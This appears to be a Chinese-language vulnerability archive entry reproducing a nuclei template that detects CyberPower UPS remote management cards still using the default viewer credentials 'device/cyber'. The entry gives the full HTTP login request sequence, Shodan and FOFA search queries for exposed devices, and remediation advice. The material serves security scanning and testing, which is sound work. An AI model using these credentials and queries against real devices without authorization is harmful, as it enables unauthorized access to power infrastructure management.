---
title: 'cyber-power-ups-default-login: CyberPower UPS Remote Management - Default Login'
cve: ''
severity: 中危
type: ''
vendor: cyberpower
product: remote_management_card
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cyberpower/cyber-power-ups-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Map3TnK1SdjNCUIMeBhiTyX0ohorWwLN44Ekunlq-V3iD7qeGsgHM5TwWgzcOGdqlmxRAdzG1bxAygTN-_36wVIlq9xWGAJjxbsXisAvEyIvBDb7rNcKe57wFA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cyberpower/cyber-power-ups-default-login.yaml
---

# cyber-power-ups-default-login: CyberPower UPS Remote Management - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Map3TnK1SdjNCUIMeBhiTyX0ohorWwLN44Ekunlq-V3iD7qeGsgHM5TwWgzcOGdqlmxRAdzG1bxAygTN-_36wVIlq9xWGAJjxbsXisAvEyIvBDb7rNcKe57wFA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：remote_management_card
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

CyberPower UPS Remote Management accepts the default device/cyber credentials for its viewer account when the factory password has not been changed.

## PoC

```yaml
id: cyber-power-ups-default-login

info:
  name: CyberPower UPS Remote Management - Default Login
  author: mr-pmillz
  severity: medium
  description: |
    CyberPower UPS Remote Management accepts the default device/cyber credentials for its viewer account when the factory password has not been changed.
  impact: |
    An attacker can obtain read-only access to UPS status and configuration information exposed to the viewer account.
  remediation: |
    Change the viewer account's default password or disable the account when it is not needed, and restrict management access to trusted networks.
  reference:
    - https://dl4jz3rbrsfum.cloudfront.net/documents/CyberPower_GU_RMCARD202.pdf
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 7
    shodan-query: 'http.html:"login_pass.cgi" http.html:"CyberPower"'
    fofa-query: 'body="login_pass.cgi" && body="CyberPower"'
    vendor: cyberpower
    product: remote_management_card
  tags: default-login,cyberpower,ups

variables:
  username: device
  password: cyber

flow: http(1) && http(2) && http(3) && http(4) && http(5) && http(6) && http(7)

http:
  - raw:
      - |
        GET /login.html HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
        internal: true

      - type: word
        part: body
        words:
          - CyberPower
          - login_pass.cgi
        condition: and
        internal: true

      - type: regex
        part: header
        internal: true
        regex:
          - '(?im)^Set-Cookie:\s*cocp=[^;\r\n]+'

  - raw:
      - |
        GET /login_pass.cgi?username={{url_encode(username)}}&password={{url_encode(password)}}&action=LOGIN HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: status
        status:
          - 303
        internal: true

  - raw:
      - |
        GET /login_pass.html HTTP/1.1
        Host: {{Hostname}}
        Cache-Control: max-age=0
        Referer: {{RootURL}}/login.html

  - raw:
      - |
        GET /login_counter.html?stap=0 HTTP/1.1
        Host: {{Hostname}}
        Referer: {{RootURL}}/login_pass.html

  - raw:
      - |
        GET /login_counter.html?stap=1 HTTP/1.1
        Host: {{Hostname}}
        Referer: {{RootURL}}/login_pass.html

  - raw:
      - |
        GET /login_counter.html?stap=2 HTTP/1.1
        Host: {{Hostname}}
        Referer: {{RootURL}}/login_pass.html

  - raw:
      - |
        GET /login.cgi?action=LOGIN HTTP/1.1
        Host: {{Hostname}}
        Referer: {{RootURL}}/login.html

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 303

      - type: regex
        part: header
        regex:
          - '(?im)^Location:\s*(?:https?://[^/]+)?/summary\.html(?:\b|[?#])'
# digest: 4b0a00483046022100b6050eb430922abaf3e13cf8795aea994507fc1f6a559208587fb16e84e0185e022100da6086bf82f23be1ec4ba8a401cc39620d11b2f43e00f45bc1825f4a8e0e6ca7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_cyber-power-ups-default-login-cyberpower-ups-remote-management-default-login.yaml`](../../pocs/2026/2026_cyber-power-ups-default-login-cyberpower-ups-remote-management-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cyberpower/cyber-power-ups-default-login.yaml
